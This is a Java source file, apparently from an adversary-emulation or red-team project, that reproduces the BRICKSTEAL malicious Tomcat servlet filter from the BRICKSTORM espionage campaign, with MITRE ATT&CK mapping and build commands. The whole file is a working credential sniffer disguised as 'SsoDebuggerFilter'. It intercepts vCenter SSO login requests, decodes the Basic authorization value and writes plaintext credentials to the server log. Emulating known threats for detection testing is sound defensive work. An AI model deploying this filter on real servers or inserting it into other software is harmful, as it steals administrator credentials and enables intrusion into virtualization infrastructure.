/**
 Emulates BRICKSTEAL malicious Apache Tomcat servlet filter for sniffing vCenter web authentication credentials
 To build manually:
 	javac -cp "servlet-api-2.5.jar:spring-web-5.2.22.RELEASE.jar" --release 8 com/vcenterutil/SsoDebuggerFilter.java
	jar cvf SsoDebuggerFilter.jar com/vcenterutil/SsoDebuggerFilter.class 
 MITRE ATT&CK Techniques:
 	T1505: Server Software Component
 CTI References:
 	https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign
	https://www.picussecurity.com/resource/blog/brickstorm-malware-unc5221-targets-tech-and-legal-sectors-in-the-united-states
 Technical references:
	https://www.baeldung.com/spring-reading-httpservletrequest-multiple-times
 */

package com.vcenterutil;

import java.io.IOException;
import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;
import java.util.Base64;

import javax.servlet.Filter;
import javax.servlet.FilterChain;
import javax.servlet.FilterConfig;
import javax.servlet.ServletContext;
import javax.servlet.ServletException;
import javax.servlet.ServletRequest;
import javax.servlet.ServletResponse;
import javax.servlet.http.HttpServletRequest;
import org.springframework.web.util.ContentCachingRequestWrapper;

public class SsoDebuggerFilter implements Filter {
    private ServletContext context;
    
    @Override
    public void init(FilterConfig filterConfig) throws ServletException {
        this.context = filterConfig.getServletContext();
        this.context.log("[SsoDebuggerFilter] Initialized");
    }

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
    throws IOException, ServletException {
        ContentCachingRequestWrapper wrappedRequest = new ContentCachingRequestWrapper((HttpServletRequest) request);
	    try {
            chain.doFilter(wrappedRequest, response);
        } finally {
	        byte[] content = wrappedRequest.getContentAsByteArray();
            if (content.length > 0) {
                String body = new String(content, StandardCharsets.UTF_8);
                String target = "CastleAuthorization=Basic+";
                int index = body.indexOf(target);
                if (index != -1) {
                    String urlEncoded = body.substring(index + target.length());
                    String base64Encoded = URLDecoder.decode(urlEncoded, "UTF-8");
                    byte[] decodedBytes = Base64.getDecoder().decode(base64Encoded);
                    String data = new String(decodedBytes);
                    this.context.log("[SsoDebuggerFilter] " + data);
                }
            }
        }
    }
    
    @Override
    public void destroy() {}
}

